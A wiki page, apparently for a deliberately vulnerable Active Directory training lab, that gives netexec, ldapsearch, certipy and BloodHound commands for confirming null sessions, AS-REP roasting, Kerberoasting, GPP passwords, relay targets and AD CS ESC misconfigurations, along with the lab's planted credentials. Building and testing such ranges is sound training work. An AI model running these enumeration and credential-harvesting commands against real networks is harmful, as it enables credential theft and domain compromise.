# Verifying the Lab

Quick checks from the `kali` VM to confirm each vulnerability class actually landed after a deploy. Replace `R` with your range number (`DC = 10.R.10.10`).

```bash
export DC=10.R.10.10 DOMAIN=spidersweb.local
```

## One-shot sweep

```bash
# SMB null session (users + shares, no creds)
nxc smb $DC -u '' -p '' --users --shares

# LDAP null session / anonymous bind (also leaks description passwords)
ldapsearch -x -H ldap://$DC -b "dc=spidersweb,dc=local" "(objectClass=user)" sAMAccountName description

# AS-REP roastable accounts exist (no creds)
nxc ldap $DC -u '' -p '' --asreproast asrep.txt

# Kerberoastable SPNs (needs any cred)
nxc ldap $DC -u arasta -p 'Backup#Admin2024' --kerberoasting kerb.txt

# Passwords in description
nxc ldap $DC -u arasta -p 'Backup#Admin2024' -M get-desc-users

# GPP cpassword in SYSVOL
nxc smb $DC -u arasta -p 'Backup#Admin2024' -M gpp_password

# SMB signing off -> relay candidates
nxc smb 10.R.10.0/24 --gen-relay-list targets.txt

# AD CS ESC enumeration (labels each ESC it finds)
certipy find -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -vulnerable -stdout
```

## What a healthy lab shows

| Check | Expected |
|---|---|
| SMB null session | user list + shares returned without creds |
| LDAP anonymous bind | directory objects returned; `arasta` / `ishkanah` descriptions contain passwords |
| AS-REP | hashes for `svc_quelaag`, `lolth` |
| Kerberoast | tickets for `svc_shelob`, `svc_aragog`, `svc_ungoliant`, `svc_mordred` |
| GPP | `anansi` / `Local*8` recovered |
| Relay list | `SRV02` (and any signing-off host) listed |
| `certipy find -vulnerable` | `VulnESC1`–`VulnESC4` flagged; ESC6 (SAN on any template), ESC7 (`lolth` ManageCA), ESC8 (web enrollment) noted |

## Confirm with BloodHound

```bash
bloodhound-python -d $DOMAIN -u lolth -p 'Spring2024!' -ns $DC -c All --zip
```

Look for the edges: `lolth` **DCSync/GetChangesAll** to the domain, `arasta` **GenericWrite** to `SRV02`, `svc_mordred` **AllowedToDelegate** to `DC01`.

## If a check comes back empty

- **ESC templates missing** → the PSGallery module install likely failed (no internet on the CA during deploy), or the CA is not on the DC. See [[Troubleshooting]] and [[Toggling ADCS ESC Paths]].
- **A whole class missing** → confirm its toggle is `true` and that you applied it to the right host/scope. See [[Toggling Vulnerabilities]].
- **Nothing resolves** → check your WireGuard tunnel is up and names are in `/etc/hosts` (see [[Attack Paths]]).
